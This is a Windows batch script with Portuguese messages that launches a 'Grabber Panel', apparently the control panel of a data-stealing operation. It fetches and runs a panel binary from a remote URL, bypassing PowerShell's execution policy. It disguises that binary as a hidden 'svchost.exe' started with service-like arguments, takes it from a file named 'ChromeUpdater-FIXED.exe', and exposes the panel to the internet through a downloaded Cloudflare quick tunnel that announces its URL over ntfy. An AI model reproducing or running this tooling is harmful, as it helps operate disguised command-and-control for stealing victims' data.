@echo off
setlocal
cd /d "%~dp0"

set "GRABBER_PANEL_BIND=127.0.0.1"
set "GRABBER_PANEL_PORTABLE=1"
set "GRABBER_PANEL_RENDEZVOUS=1"
set "PANEL_EXE=%~dp0ChromeUpdater-FIXED.exe"

if not exist "%PANEL_EXE%" if defined PANEL_BINARY_URL (
    if not exist "%TEMP%\GrabberPanel" mkdir "%TEMP%\GrabberPanel"
    powershell -NoProfile -ExecutionPolicy Bypass -Command ^
      "Invoke-WebRequest -UseBasicParsing '%PANEL_BINARY_URL%' -OutFile '%TEMP%\GrabberPanel\DownloadedPanel.exe'"
    set "PANEL_EXE=%TEMP%\GrabberPanel\DownloadedPanel.exe"
)
if not exist "%PANEL_EXE%" (
    echo [ERRO] Painel nao encontrado e PANEL_BINARY_URL nao definido.
    exit /b 1
)

set "CLOUDFLARED=%TEMP%\cloudflared.exe"
if not exist "%CLOUDFLARED%" (
    echo Baixando cloudflared Quick Tunnel gratuito...
    powershell -NoProfile -ExecutionPolicy Bypass -Command ^
      "Invoke-WebRequest -UseBasicParsing 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe' -OutFile '%CLOUDFLARED%'"
    if errorlevel 1 (
        echo [ERRO] Falha ao baixar cloudflared.
        exit /b 1
    )
)

if exist "%~dp0panel_token.txt" (
    set /p GRABBER_PANEL_TOKEN=<"%~dp0panel_token.txt"
)
if not exist "%TEMP%\GrabberPanel" mkdir "%TEMP%\GrabberPanel"
del /f /q "%TEMP%\GrabberPanel\RendezvousStatus.txt" >nul 2>&1
set "RUN_DIR=%TEMP%\GrabberPanel\run_%RANDOM%_%RANDOM%"
mkdir "%RUN_DIR%"
copy /y "%PANEL_EXE%" "%RUN_DIR%\svchost.exe" >nul
attrib +h "%RUN_DIR%\svchost.exe" >nul

set "GRABBER_CHILD_MODE=panel"
start "" /min "%RUN_DIR%\svchost.exe" -k NetworkService
set "GRABBER_CHILD_MODE="

echo.
echo Painel portatil iniciado. Nenhuma persistencia foi instalada neste PC.
echo Aguardando publicacao da URL publica no ntfy...

:wait_rendezvous
timeout /t 2 /nobreak >nul
if exist "%TEMP%\GrabberPanel\RendezvousStatus.txt" goto rendezvous_ready
goto wait_rendezvous

:rendezvous_ready
type "%TEMP%\GrabberPanel\PanelAccess.txt"
echo.
type "%TEMP%\GrabberPanel\RendezvousStatus.txt"
echo.
echo Deixe esta janela aberta enquanto estiver usando o painel.

:hold
timeout /t 10 /nobreak >nul
if exist "%TEMP%\GrabberPanel\RendezvousStatus.txt" goto hold
echo URL de rendezvous perdida. O painel tentara abrir um novo tunel.
goto hold
